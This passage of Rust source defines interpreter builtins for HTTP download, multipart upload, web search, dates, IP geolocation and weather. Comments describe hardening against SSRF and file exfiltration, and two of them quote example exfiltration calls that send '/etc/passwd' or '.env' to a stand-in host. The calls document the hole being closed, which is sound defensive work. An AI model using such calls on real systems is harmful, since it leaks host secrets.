    // miss (the soft Ok(false) contract stays with the network/write
    // failures only).
    check_url_host_allowed(&url, "http_download")?;
    if parse_robots_flag(args) {
        enforce_robots(&url, "http_download")?;
    }

    // №475 (issue #723): the destination is resolved and gated at WRITE
    // time (fs_gate::open_write below) — the policy refusals (sandbox,
    // deny-list, serve containment) are LOUD; the network/OS failures
    // keep the soft Ok(false) contract. The early soft pre-check is gone:
    // a policy refusal is a signal, not an environmental miss.

    // Optional 3rd arg: headers (String auth token or Struct).
    // Same extraction logic as http_get, but inlined (no retry_config
    // here — downloads are non-idempotent at the file-system level:
    // a partial write after a mid-download retry would leave a corrupt
    // file on disk. Fail fast, let the caller retry explicitly if they
    // want to).
    let mut extra_headers: Vec<(String, String)> = Vec::new();
    if let Some(ha) = args.get(2) {
        match ha {
            Value::String(auth_token) => {
                if !auth_token.is_empty() {
                    extra_headers.push((
                        "Authorization".to_string(),
                        format!("Bearer {}", auth_token),
                    ));
                }
            }
            Value::Struct { fields, .. } => {
                for (key, val) in fields {
                    if let Value::String(v) = val {
                        extra_headers.push((key.clone(), v.clone()));
                    }
                }
            }
            _ => {
                // Tolerate other types silently — soft-failure would lose
                // the type-mismatch signal; instead return false to keep
                // the function total, and let the caller notice.
                return Ok(Value::Bool(false));
            }
        }
    }

    // Наряд №261: URL гейтится SSRF-guard'ом как у остальных трёх
    // эгресс-билтинов — раньше download строил свой клиент и шёл напрямую,
    // мимо apply_ssrf_resolves: 127.0.0.1/10.0.0.0/metadata скачивались
    // без флага. Отказ гейта — ГРОМКАЯ ошибка (паритет с http_get: это
    // отказ политики, а не «сеть не удалась»); сетевые/записные неудачи
    // ниже остаются soft Ok(false) — контракт №76/№252 не тронут.
    // Redirect-политика none() — как у остальных трёх: 3xx-ответ
    // записывается в файл как есть, решение за программой.
    let builder = apply_ssrf_resolves(
        reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_secs(30))
            .redirect(reqwest::redirect::Policy::none()),
        &url,
    )?;
    let client = match builder.build() {
        Ok(c) => c,
        Err(_) => return Ok(Value::Bool(false)),
    };

    let mut req = client.get(&url);
    for (k, v) in &extra_headers {
        req = req.header(k.as_str(), v.as_str());
    }
    // N4: the UA identity (the caller's explicit header wins) and the
    // per-host pacing.
    req = apply_user_agent(&extra_headers, req);
    respect_min_interval(&url_pace_key(&url));

    let resp = match req.send() {
        Ok(r) => r,
        Err(_) => return Ok(Value::Bool(false)),
    };

    let status = resp.status().as_u16();
    if status >= 400 {
        return Ok(Value::Bool(false));
    }

    let bytes = match resp.bytes() {
        Ok(b) => b,
        Err(_) => return Ok(Value::Bool(false)),
    };

    // №475 (issue #723, audit group A): the DESTINATION write now goes
    // through the facade — the hard write-deny (no app.mlog/.env
    // overwrites), the deny-list with the allowlist crane, and the serve
    // data-dir containment on top of the sandbox+TOCTOU mechanics it
    // already had. Soft-failure contract unchanged (Ok(false) on
    // failure; the POLICY refusals stay LOUD — an attempted overwrite of
    // the application image is a signal, not an environmental miss).
    let mut file = match crate::fs_gate::open_write(&dest, "http_download", false) {
        Ok(f) => f,
        Err(e) => {
            if e.contains("[SANDBOX_VIOLATION]") || e.contains("[SANDBOX_SENSITIVE_PATH]") {
                return Err(e);
            }
            return Ok(Value::Bool(false));
        }
    };
    match file.write_all(&bytes) {
        Ok(_) => Ok(Value::Bool(true)),
        Err(_) => Ok(Value::Bool(false)),
    }
}

/// Return current Unix timestamp as Float (seconds since epoch).
/// Usage: now() -> Float
pub(crate) fn builtin_now(args: &[Value]) -> Result<Value, String> {
    let _ = args;
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs_f64())
        .unwrap_or(0.0);
    Ok(Value::Float(now))
}

/// sleep(seconds) — block the current execution thread for the given duration.
/// Uses std::thread::sleep because the interpreter runs on a blocking thread
/// (via tokio::task::block_in_place in server.rs). Safe: does not block the
/// tokio async runtime worker. Maximum 60 seconds to prevent accidental hangs.
pub(crate) fn builtin_sleep(args: &[Value]) -> Result<Value, String> {
    let secs = match args.first() {
        Some(Value::Float(f)) => *f,
        _ => return Err("sleep() expects a numeric duration (Float)".to_string()),
    };
    const MAX_SECS: f64 = 60.0;
    if secs < 0.0 {
        return Err("sleep() duration must be non-negative".to_string());
    }
    if secs > MAX_SECS {
        return Err(format!(
            "sleep() duration capped at {} seconds (got {})",
            MAX_SECS, secs
        ));
    }
    std::thread::sleep(std::time::Duration::from_secs_f64(secs));
    Ok(Value::Unit)
}

pub(crate) fn builtin_require(args: &[Value]) -> Result<Value, String> {
    if args.is_empty() {
        return Err("require() requires 1 argument (bool expression)".to_string());
    }
    match &args[0] {
        Value::Bool(true) => Ok(Value::Unit),
        Value::Bool(false) => {
            let msg = if args.len() > 1 {
                match &args[1] {
                    Value::String(s) => s.clone(),
                    other => format!("{:?}", other),
                }
            } else {
                "require assertion failed".to_string()
            };
            Err(format!("require assertion failed: {}", msg))
        }
        other => Err(format!(
            "require() expected Bool, got {}",
            other.type_name()
        )),
    }
}

pub(crate) fn builtin_http_post_multipart(args: &[Value]) -> Result<Value, String> {
    let url = expect_string_arg("http_post_multipart", args, 0)?;
    let fields = match args.get(1) {
        Some(Value::Struct { fields, .. }) => fields.clone(),
        _ => {
            return Err(
                "http_post_multipart() requires Struct as 2nd argument (fields)".to_string(),
            )
        }
    };
    let files = match args.get(2) {
        Some(Value::Struct { fields, .. }) => fields.clone(),
        _ => {
            return Err("http_post_multipart() requires Struct as 3rd argument (files)".to_string())
        }
    };

    // N4 (gh#1213): the egress allowlist gate — the №261 four-egress
    // parity (all four egress builtins behind the same gate stack).
    check_url_host_allowed(&url, "http_post_multipart")?;

    // ── Наряд №260: файловые поля — через песочницу ─────────────────────
    // Раньше каждое файловое поле читалось `std::fs::read(path)` по СЫРОМУ
    // пути из аргумента программы — единственное файловое чтение билтинов
    // вне песочницы (read_file/delete_file/http_download — все за ней).
    // Любой роут/шаблон, куда попадает недоверенная строка, мог отправить
    // произвольный файл хоста на URL из программы — примитив эксфильтрации:
    //   http_post_multipart("https://evil.example", {}, {"f": "../../etc/passwd"})
    // Каждый путь прогоняется через SSOT песочницы ДО построения клиента и
    // запроса; нарушение — ГРОМКАЯ ошибка со стабильным кодом
    // [SANDBOX_VIOLATION] (лекало write_file, №252/№254). Относительные
    // пути внутри песочницы работают как раньше — легитимный кейс
    // «отправить файл, созданный программой» не сломан. Читается
    // канонический путь (№252: путь, безопасный к использованию).
    // №475: the raw path strings are kept; the RESOLUTION and the full
    // ingest gate happen at read time (fs_gate::read_bytes) — the early
    // sandbox resolution here remains as the loud pre-check (the same
    // contract the №260 comment pins below).
    let mut file_parts: Vec<(String, String, String)> = Vec::new();
    for (key, val) in &files {
        if let Value::String(path) = val {
            let _safe = sandbox_path_ex(path, SandboxMode::ForRead)
                .map_err(|e| format!("http_post_multipart(): {}", sandbox_violation(e)))?;
            let file_name = std::path::Path::new(path)
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("file")
                .to_string();
            file_parts.push((key.clone(), path.clone(), file_name));
        }
    }

    // ── №1060 (ZG-12, issue #2208): the optional 4th argument — the egress
    // opts, the CLOSED dictionary form (the owner's decision (b): NOT
    // breaking — the limit is an opt-in, not a signature change; the
    // dictionary is closed so a typo never silently becomes a no-op).
    //   {max_bytes: N, timeout_ms: N}
    // An absent 4th argument keeps the historical behavior verbatim (the
    // 120 s timeout, no body cap) — the honest limitation lives in
    // docs/limitations.md until the owner moves the default.
    struct MultipartOpts {
        max_bytes: Option<u64>,
        timeout_ms: Option<u64>,
    }
    let opts = match args.get(3) {
        None => MultipartOpts {
            max_bytes: None,
            timeout_ms: None,
        },
        Some(Value::Struct { fields: of, .. }) => {
            let mut parsed = MultipartOpts {
                max_bytes: None,
                timeout_ms: None,
            };
            for (k, v) in of {
                match (k.as_str(), v) {
                    ("max_bytes", Value::Float(n)) if *n >= 1.0 && n.fract() == 0.0 => {
                        parsed.max_bytes = Some(*n as u64);
                    }
                    ("timeout_ms", Value::Float(n)) if *n >= 1.0 && n.fract() == 0.0 => {
                        parsed.timeout_ms = Some(*n as u64);
                    }
                    ("max_bytes", _) | ("timeout_ms", _) => {
                        return Err(format!(
                            "http_post_multipart(): [MPART_OPTS_BAD_VALUE] the opts value for '{}' must be a whole number ≥ 1, got {}",
                            k,
                            v.type_name()
                        ));
                    }
                    _ => {
                        return Err(format!(
                            "http_post_multipart(): [MPART_OPTS_UNKNOWN_FIELD] the opts dictionary is CLOSED — the known fields are max_bytes and timeout_ms, got '{}'",
                            k
                        ));
                    }
                }
            }
            parsed
        }
        Some(other) => {
            return Err(format!(
                "http_post_multipart(): [MPART_OPTS_SHAPE] the optional 4th argument must be a Struct {{max_bytes, timeout_ms}}, got {}",
                other.type_name()
            ));
        }
    };
    let total_cap = opts.max_bytes;

    // Наряд №261: redirect-политика none() — как у http_post (см. комментарий
    // там): редирект-хоп резолвился бы заново без повторного SSRF-пина.
    // Ответ 3xx возвращается как есть — решение за программой.
    let client = apply_ssrf_resolves(
        reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_millis(
                // №1060: the opts timeout_ms overrides the historical
                // 120 s default; the whole-request timeout (the same
                // semantics as №1040's stream gate — a loud local error,
                // never a silent partial send).
                opts.timeout_ms.unwrap_or(120_000),
            ))
            .redirect(reqwest::redirect::Policy::none()),
        &url,
    )?
    .build()
    .map_err(|e| format!("http_post_multipart(): client error: {}", e))?;

    let mut form = reqwest::blocking::multipart::Form::new();

    // Add text fields
    for (key, val) in &fields {
        if let Value::String(v) = val {
            form = form.text(key.clone(), v.clone());
        }
    }

    // Add file fields (paths pre-validated by the sandbox — see above)
    // №475: the READ goes through the full ingest gate (deny-list +
    // allowlist crane + serve containment) — the remaining exfil
    // primitive (http_post_multipart("…", {}, {"f": ".env"})) closes.
    let mut already_read: std::collections::HashMap<String, Vec<u8>> =
        std::collections::HashMap::new();
    for (key, raw_path, file_name) in &file_parts {
        let file_bytes = crate::fs_gate::read_bytes(raw_path, "http_post_multipart file field")
            .map_err(|e| {
                format!(
                    "http_post_multipart(): cannot read file '{}': {}",
                    raw_path, e
                )
            })?;
        // №1060: the max_bytes cap — checked on the RAW bytes as they are
        // read, cumulative over the file fields (a bytes cap is a loud
        // refusal BEFORE any send: never a silent truncation of the part).
        if let Some(cap) = total_cap {
            let sent_so_far: u64 = file_parts
                .iter()
                .filter(|(k, _, _)| k != key)
                .filter_map(|(k, _, _)| already_read.get(k).map(|b: &Vec<u8>| b.len() as u64))
                .sum();
            if (sent_so_far + file_bytes.len() as u64) > cap {
                return Err(format!(
                    "http_post_multipart(): [MPART_BODY_TOO_LARGE] the total payload exceeds max_bytes={} ({} bytes so far, file '{}' adds {}) — the request is refused before any send, no truncation",
                    cap, sent_so_far, raw_path, file_bytes.len()
                ));
            }
        }
        let part = reqwest::blocking::multipart::Part::bytes(file_bytes.clone())
            .file_name(file_name.clone());
        already_read.insert(key.clone(), file_bytes);
        form = form.part(key.clone(), part);
    }

    // N4: the per-host pacing before the single multipart send.
    respect_min_interval(&url_pace_key(&url));
    let resp = client
        .post(&url)
        .header("User-Agent", http_user_agent())
        .multipart(form)
        .send()
        .map_err(|e| format!("http_post_multipart(): request failed: {}", e))?;

    let status = resp.status().as_u16();
    let resp_body = resp.text().unwrap_or_default();

    if status >= 400 {
        return Err(format!(
            "http_post_multipart() returned status {}: {}",
            status, resp_body
        ));
    }

    Ok(Value::String(resp_body))
}

/// `web_search(query, num_results?) -> String` — search via SerpAPI.
/// Uses SERPAPI_KEY env var. Returns raw JSON string.
/// Usage: web_search("query") -> JSON string
/// Usage: web_search("query", 5) -> JSON string with 5 results
pub(crate) fn builtin_web_search(args: &[Value]) -> Result<Value, String> {
    let query = expect_string_arg("web_search", args, 0)?;
    let num: i32 = match args.get(1) {
        Some(Value::Float(n)) => *n as i32,
        _ => 10,
    };

    let api_key = std::env::var("SERPAPI_KEY").unwrap_or_default();
    if api_key.is_empty() {
        return Err("web_search(): SERPAPI_KEY env var not set".to_string());
    }

    let client = reqwest::blocking::Client::builder()
        .timeout(std::time::Duration::from_secs(15))
        .build()
        .map_err(|e| format!("web_search(): client error: {}", e))?;

    let encoded_query = urlencoding::encode(&query);
    let url = format!(
        "https://serpapi.com/search.json?q={}&num={}&api_key={}&hl=ru",
        encoded_query, num, api_key
    );

    let resp = client
        .get(&url)
        .send()
        .map_err(|e| format!("web_search(): request failed: {}", e))?;

    let body = resp
        .text()
        .map_err(|e| format!("web_search(): failed to read response: {}", e))?;

    Ok(Value::String(body))
}

// ── v0.8.0 — format_date (enhanced) ──────────────────────
/// Weekday names: Monday=0 (converted from libc Sunday=0).
const WEEKDAY_NAMES_MON: [&str; 7] = [
    "Monday",
    "Tuesday",
    "Wednesday",
    "Thursday",
    "Friday",
    "Saturday",
    "Sunday",
];

/// Month names (1-indexed).
const MONTH_NAMES: [&str; 12] = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
];
const MONTH_ABBR: [&str; 12] = [
    "Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec",
];

/// `format_date(format)` — format current time.
/// `format_date(format, timestamp)` — format given unix timestamp (Float seconds).
/// v0.8.0: supports %y %I %p %A %a %B %b %j %w %W %% in addition to %Y %m %d %H %M %S %F %T %R.
pub(crate) fn builtin_format_date(args: &[Value]) -> Result<Value, String> {
    let fmt_str = if args.is_empty() {
        "%Y-%m-%d %H:%M:%S".to_string()
    } else {
        expect_string_arg("format_date", args, 0)?
    };

    let timestamp = if args.len() >= 2 {
        match &args[1] {
            Value::Float(f) => *f,
            _ => {
                return Err(format!(
                    "format_date(): timestamp must be Float, got {}",
                    args[1].type_name()
                ))
            }
        }
    } else {
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs_f64())
            .unwrap_or(0.0)
    };

    let secs = timestamp as i64;
    let dt = chrono::Local
        .timestamp_opt(secs, 0)
        .single()
        .unwrap_or_else(chrono::Local::now);

    let y = dt.year() as u32;
    let mo = dt.month();
    let d = dt.day();
    let h = dt.hour();
    let mi = dt.minute();
    let s = dt.second();
    let wday_mon = dt.weekday().num_days_from_monday();
    let day_of_year = dt.ordinal();
    let week_num = ((day_of_year as i32 + 6 - wday_mon as i32) / 7).max(1) as u32;
    let ampm = if h >= 12 { "PM" } else { "AM" };
    let h12 = if h == 0 {
        12
    } else if h > 12 {
        h - 12
    } else {
        h
    };

    let result = match fmt_str.as_str() {
        "%F" => format!("{:04}-{:02}-{:02}", y, mo, d),
        "%T" => format!("{:02}:{:02}:{:02}", h, mi, s),
        "%R" => format!("{:02}:{:02}", h, mi),
        "%Y-%m-%d" => format!("{:04}-{:02}-{:02}", y, mo, d),
        "%d.%m.%Y" => format!("{:02}.{:02}.{:04}", d, mo, y),
        _ => {
            let mut out = String::new();
            let mut chars = fmt_str.chars().peekable();
            while let Some(ch) = chars.next() {
                if ch == '%' {
                    match chars.next() {
                        Some('Y') => out.push_str(&format!("{:04}", y)),
                        Some('y') => out.push_str(&format!("{:02}", y % 100)),
                        Some('m') => out.push_str(&format!("{:02}", mo)),
                        Some('d') => out.push_str(&format!("{:02}", d)),
                        Some('H') => out.push_str(&format!("{:02}", h)),
                        Some('I') => out.push_str(&format!("{:02}", h12)),
                        Some('M') => out.push_str(&format!("{:02}", mi)),
                        Some('S') => out.push_str(&format!("{:02}", s)),
                        Some('p') => out.push_str(ampm),
                        Some('A') => out.push_str(WEEKDAY_NAMES_MON[wday_mon as usize]),
                        Some('a') => out.push_str(&WEEKDAY_NAMES_MON[wday_mon as usize][..3]),
                        Some('B') => out.push_str(MONTH_NAMES[(mo - 1) as usize]),
                        Some('b') => out.push_str(MONTH_ABBR[(mo - 1) as usize]),
                        Some('j') => out.push_str(&format!("{:03}", day_of_year)),
                        Some('w') => out.push_str(&format!("{}", wday_mon)),
                        Some('W') => out.push_str(&format!("{:02}", week_num)),
                        Some('%') => out.push('%'),
                        Some('F') => out.push_str(&format!("{:04}-{:02}-{:02}", y, mo, d)),
                        Some('T') => out.push_str(&format!("{:02}:{:02}:{:02}", h, mi, s)),
                        Some('R') => out.push_str(&format!("{:02}:{:02}", h, mi)),
                        Some(c) => {
                            out.push('%');
                            out.push(c);
                        }
                        None => out.push('%'),
                    }
                } else {
                    out.push(ch);
                }
            }
            out
        }
    };
    Ok(Value::String(result))
}

pub(crate) fn date_is_leap(year: i32) -> bool {
    (year % 4 == 0 && year % 100 != 0) || (year % 400 == 0)
}

pub(crate) fn date_days_in_month(year: i32, month: u32) -> u32 {
    match month {
        1 | 3 | 5 | 7 | 8 | 10 | 12 => 31,
        4 | 6 | 9 | 11 => 30,
        2 => {
            if date_is_leap(year) {
                29
            } else {
                28
            }
        }
        _ => 30,
    }
}

pub(crate) fn make_date_struct(type_name: &str, pairs: Vec<(&str, Value)>) -> Value {
    let mut map = std::collections::HashMap::new();
    for (k, v) in pairs {
        map.insert(k.to_string(), v);
    }
    Value::Struct {
        type_name: type_name.to_string(),
        fields: map,
    }
}

/// `date_parts(timestamp?)` — returns struct with all date components via libc.
pub(crate) fn builtin_date_parts(args: &[Value]) -> Result<Value, String> {
    let ts = if args.is_empty() {
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs_f64())
            .unwrap_or(0.0)
    } else {
        expect_float_arg("date_parts", args, 0)?
    };
    let secs = ts as i64;
    let dt = chrono::Local
        .timestamp_opt(secs, 0)
        .single()
        .unwrap_or_else(chrono::Local::now);

    let y = dt.year() as u32;
    let mo = dt.month();
    let d = dt.day();
    let h = dt.hour();
    let mi = dt.minute();
    let s = dt.second();
    let wday_mon = dt.weekday().num_days_from_monday();
    let day_of_year = dt.ordinal();
    let week_num = ((day_of_year as i32 + 6 - wday_mon as i32) / 7).max(1) as u32;

    Ok(make_date_struct(
        "Date",
        vec![
            ("year", Value::Float(y as f64)),
            ("month", Value::Float(mo as f64)),
            ("day", Value::Float(d as f64)),
            ("hour", Value::Float(h as f64)),
            ("minute", Value::Float(mi as f64)),
            ("second", Value::Float(s as f64)),
            ("weekday", Value::Float(wday_mon as f64)),
            (
                "weekday_name",
                Value::String(WEEKDAY_NAMES_MON[wday_mon as usize].to_string()),
            ),
            (
                "month_name",
                Value::String(MONTH_NAMES[(mo - 1) as usize].to_string()),
            ),
            ("day_of_year", Value::Float(day_of_year as f64)),
            ("week_number", Value::Float(week_num as f64)),
            ("timestamp", Value::Float(ts)),
        ],
    ))
}

/// `days_between(ts1, ts2)` — absolute difference in days.
pub(crate) fn builtin_days_between(args: &[Value]) -> Result<Value, String> {
    let ts1 = expect_float_arg("days_between", args, 0)?;
    let ts2 = expect_float_arg("days_between", args, 1)?;
    Ok(Value::Float((ts1 - ts2).abs() / 86400.0))
}

/// `days_in_month(year, month)` — days in given month (1-12).
pub(crate) fn builtin_days_in_month(args: &[Value]) -> Result<Value, String> {
    let year = expect_float_arg("days_in_month", args, 0)? as i32;
    let month = expect_float_arg("days_in_month", args, 1)? as u32;
    if !(1..=12).contains(&month) {
        return Err("days_in_month() month must be 1-12".to_string());
    }
    Ok(Value::Float(date_days_in_month(year, month) as f64))
}

/// `is_leap_year(year)` — Gregorian leap year check.
pub(crate) fn builtin_is_leap_year(args: &[Value]) -> Result<Value, String> {
    Ok(Value::Bool(date_is_leap(
        expect_float_arg("is_leap_year", args, 0)? as i32,
    )))
}

/// `add_days(timestamp, days)` — add/subtract days to timestamp.
pub(crate) fn builtin_add_days(args: &[Value]) -> Result<Value, String> {
    let ts = expect_float_arg("add_days", args, 0)?;
    let days = expect_float_arg("add_days", args, 1)?;
    Ok(Value::Float(ts + days * 86400.0))
}

/// `add_hours(timestamp, hours)` — add/subtract hours to timestamp.
pub(crate) fn builtin_add_hours(args: &[Value]) -> Result<Value, String> {
    let ts = expect_float_arg("add_hours", args, 0)?;
    let hours = expect_float_arg("add_hours", args, 1)?;
    Ok(Value::Float(ts + hours * 3600.0))
}

/// `weekday_name(timestamp)` — full weekday name ("Monday".."Sunday").
pub(crate) fn builtin_weekday_name(args: &[Value]) -> Result<Value, String> {
    let ts = expect_float_arg("weekday_name", args, 0)?;
    let secs = ts as i64;
    let dt = chrono::Local
        .timestamp_opt(secs, 0)
        .single()
        .unwrap_or_else(chrono::Local::now);
    let wday_mon = dt.weekday().num_days_from_monday();
    Ok(Value::String(
        WEEKDAY_NAMES_MON[wday_mon as usize].to_string(),
    ))
}

/// `geo_ip(ip?)` — geolocate by IP. Uses ip-api.com (free, no key).
/// Returns Struct {ip, city, region, country, country_code, lat, lon, isp, timezone}.
pub(crate) fn builtin_geo_ip(args: &[Value]) -> Result<Value, String> {
    let ip = match args.first() {
        Some(Value::String(s)) if !s.is_empty() => s.clone(),
        _ => String::new(),
    };
    let url = if ip.is_empty() {
        "http://ip-api.com/json/".to_string()
    } else {
        format!("http://ip-api.com/json/{}", ip)
    };
    let client = reqwest::blocking::Client::builder()
        .timeout(std::time::Duration::from_secs(10))
        .build()
        .map_err(|e| format!("geo_ip() client error: {}", e))?;
    let resp = client
        .get(&url)
        .send()
        .map_err(|e| format!("geo_ip() request failed: {}", e))?;
    let body = resp.text().unwrap_or_default();
    let json: serde_json::Value =
        serde_json::from_str(&body).map_err(|e| format!("geo_ip() parse error: {}", e))?;
    if json.get("status").and_then(|v| v.as_str()) != Some("success") {
        let msg = json
            .get("message")
            .and_then(|v| v.as_str())
            .unwrap_or("unknown error");
        return Err(format!("geo_ip() API error: {}", msg));
    }
    let g = |key: &str| -> Value {
        json.get(key)
            .map(|v| match v {
                serde_json::Value::String(s) => Value::String(s.clone()),
                serde_json::Value::Number(n) => Value::Float(n.as_f64().unwrap_or(0.0)),
                serde_json::Value::Null => Value::String(String::new()),
                _ => Value::String(v.to_string()),
            })
            .unwrap_or(Value::String(String::new()))
    };
    Ok(make_date_struct(
        "GeoLocation",
        vec![
            ("ip", g("query")),
            ("city", g("city")),
            ("region", g("regionName")),
            ("country", g("country")),
            ("country_code", g("countryCode")),
            ("lat", g("lat")),
            ("lon", g("lon")),
            ("isp", g("isp")),
            ("timezone", g("timezone")),
        ],
    ))
}

/// `geo_distance(lat1, lon1, lat2, lon2, unit?)` — haversine distance. unit: "km"(default), "mi", "nm", "m".
pub(crate) fn builtin_geo_distance(args: &[Value]) -> Result<Value, String> {
    let lat1 = expect_float_arg("geo_distance", args, 0)?;
    let lon1 = expect_float_arg("geo_distance", args, 1)?;
    let lat2 = expect_float_arg("geo_distance", args, 2)?;
    let lon2 = expect_float_arg("geo_distance", args, 3)?;
    let unit = match args.get(4) {
        Some(Value::String(s)) => s.as_str(),
        _ => "km",
    };
    let to_rad = |d: f64| d * std::f64::consts::PI / 180.0;
    let dlat = to_rad(lat2 - lat1);
    let dlon = to_rad(lon2 - lon1);
    let a = (dlat / 2.0).sin().powi(2)
        + to_rad(lat1).cos() * to_rad(lat2).cos() * (dlon / 2.0).sin().powi(2);
    let c = 2.0 * a.sqrt().atan2((1.0 - a).sqrt());
    let km = 6371.0 * c;
    Ok(Value::Float(match unit {
        "mi" => km * 0.621371,
        "nm" => km * 0.539957,
        "m" => km * 1000.0,
        _ => km,
    }))
}

/// WMO weather codes to human-readable description.
pub(crate) fn wmo_description(code: i64) -> &'static str {
    match code {
        0 => "Clear sky",
        1 => "Mainly clear",
        2 => "Partly cloudy",
        3 => "Overcast",
        45 | 48 => "Fog",
        51 | 53 | 55 => "Drizzle",
        56 | 57 => "Freezing drizzle",
        61 | 63 | 65 => "Rain",
        66 | 67 => "Freezing rain",
        71 | 73 | 75 => "Snow fall",
        77 => "Snow grains",
        80..=82 => "Rain showers",
        85 | 86 => "Snow showers",
        95 => "Thunderstorm",
        96 | 99 => "Thunderstorm with hail",
        _ => "Unknown",
    }
}

/// Resolve city name to (lat, lon) via Open-Meteo geocoding (free, no key).
pub(crate) fn geo_resolve_city(city: &str) -> Result<(f64, f64), String> {
    let url = format!(
        "https://geocoding-api.open-meteo.com/v1/search?name={}&count=1&language=en&format=json",
        urlencoding::encode(city)
    );
    let client = reqwest::blocking::Client::builder()
        .timeout(std::time::Duration::from_secs(10))
        .build()
        .map_err(|e| format!("weather() client error: {}", e))?;
    let body = client
        .get(&url)
        .send()
        .map_err(|e| format!("weather() geocoding failed: {}", e))?
        .text()
        .unwrap_or_default();
    let json: serde_json::Value = serde_json::from_str(&body)
        .map_err(|e| format!("weather() geocoding parse error: {}", e))?;
    let results = json
        .get("results")
        .and_then(|r| r.as_array())
        .ok_or_else(|| format!("weather() city not found: {}", city))?;
    if results.is_empty() {
        return Err(format!("weather() city not found: {}", city));
    }
    let first = &results[0];
    let lat = first
        .get("latitude")
        .and_then(|v| v.as_f64())
        .unwrap_or(0.0);
    let lon = first
        .get("longitude")
        .and_then(|v| v.as_f64())
        .unwrap_or(0.0);
    Ok((lat, lon))
}

/// `weather(city_or_lat, lon?)` — current weather via Open-Meteo (FREE, no API key).
/// `weather("Minsk")` or `weather(53.9, 27.57)`.
/// Returns Struct {temp, feels_like, temp_min, temp_max, humidity, description,
///   wind_speed, wind_direction, pressure, cloud_cover, is_day, city, country}.
pub(crate) fn builtin_weather(args: &[Value]) -> Result<Value, String> {
    let (lat, lon, resolved_city) = if args.len() >= 2 {
        let lat = expect_float_arg("weather", args, 0)?;
        let lon = expect_float_arg("weather", args, 1)?;
        (lat, lon, String::new())
    } else {
        let city = expect_string_arg("weather", args, 0)?;
        let (lat, lon) = geo_resolve_city(&city)?;
        (lat, lon, city)
    };
    let url = format!(
        "https://api.open-meteo.com/v1/forecast?latitude={}&longitude={}&current=temperature_2m,relative_humidity_2m,apparent_temperature,weather_code,wind_speed_10m,wind_direction_10m,surface_pressure,cloud_cover,is_day&timezone=auto",
        lat, lon
    );
    let client = reqwest::blocking::Client::builder()
        .timeout(std::time::Duration::from_secs(15))
        .build()
        .map_err(|e| format!("weather() client error: {}", e))?;
    let resp = client
        .get(&url)
        .send()
        .map_err(|e| format!("weather() request failed: {}", e))?;
    let status = resp.status().as_u16();
    let body = resp.text().unwrap_or_default();
    if status >= 400 {
        return Err(format!("weather() API error {}: {}", status, body));
    }
    let json: serde_json::Value =
        serde_json::from_str(&body).map_err(|e| format!("weather() parse error: {}", e))?;
    let cur = json
        .get("current")
        .ok_or("weather() missing 'current' in response")?;
    let gf = |key: &str| -> f64 { cur.get(key).and_then(|v| v.as_f64()).unwrap_or(0.0) };
    let code = gf("weather_code") as i64;
    let desc = wmo_description(code).to_string();
    Ok(make_date_struct(
        "Weather",
        vec![
            ("temp", Value::Float(gf("temperature_2m"))),
            ("feels_like", Value::Float(gf("apparent_temperature"))),
            ("temp_min", Value::Float(gf("temperature_2m"))),
            ("temp_max", Value::Float(gf("temperature_2m"))),
            ("humidity", Value::Float(gf("relative_humidity_2m"))),
            ("description", Value::String(desc)),
            ("wind_speed", Value::Float(gf("wind_speed_10m"))),
            ("wind_direction", Value::Float(gf("wind_direction_10m"))),
            ("pressure", Value::Float(gf("surface_pressure"))),
            ("cloud_cover", Value::Float(gf("cloud_cover"))),
            ("is_day", Value::Float(gf("is_day"))),
            ("city", Value::String(resolved_city)),
            ("country", Value::String(String::new())),
        ],
    ))
}

/// `weather_forecast(city_or_lat, lon?, days?)` — multi-day forecast via Open-Meteo (FREE, no API key).
/// `weather_forecast("Minsk", 7)` or `weather_forecast(53.9, 27.57, 3)`.
/// Default: 7 days. Max: 16 days. Returns List of DayForecast structs.
pub(crate) fn builtin_weather_forecast(args: &[Value]) -> Result<Value, String> {
    let (lat, lon) = if args.len() >= 2 && matches!(&args[1], Value::Float(_)) {
        let la = expect_float_arg("weather_forecast", args, 0)?;
        let lo = expect_float_arg("weather_forecast", args, 1)?;
        (la, lo)
    } else {
        let city = expect_string_arg("weather_forecast", args, 0)?;
        geo_resolve_city(&city)?
    };
    let mut days: u32 = 7;
    if args.len() == 2 && matches!(&args[1], Value::Float(_)) {
        days = expect_float_arg("weather_forecast", args, 1)? as u32;
    } else if args.len() >= 3 {
        days = expect_float_arg("weather_forecast", args, 2)? as u32;
    }
    days = days.clamp(1, 16);
    let url = format!(
        "https://api.open-meteo.com/v1/forecast?latitude={}&longitude={}&daily=weather_code,temperature_2m_max,temperature_2m_min,precipitation_sum,wind_speed_10m_max,sunrise,sunset,uv_index_max&timezone=auto&forecast_days={}",
        lat, lon, days
    );
    let client = reqwest::blocking::Client::builder()
        .timeout(std::time::Duration::from_secs(20))
        .build()
        .map_err(|e| format!("weather_forecast() client error: {}", e))?;
    let resp = client
        .get(&url)
        .send()
        .map_err(|e| format!("weather_forecast() request failed: {}", e))?;
    let status = resp.status().as_u16();
    let body = resp.text().unwrap_or_default();
    if status >= 400 {
        return Err(format!("weather_forecast() API error {}: {}", status, body));
    }
    let json: serde_json::Value = serde_json::from_str(&body)
        .map_err(|e| format!("weather_forecast() parse error: {}", e))?;
    let daily = json
        .get("daily")
        .ok_or("weather_forecast() missing 'daily' in response")?;
    let dates = daily
        .get("time")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let codes = daily
        .get("weather_code")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let tmax = daily
        .get("temperature_2m_max")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let tmin = daily
        .get("temperature_2m_min")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let precip = daily
        .get("precipitation_sum")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let wind = daily
        .get("wind_speed_10m_max")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
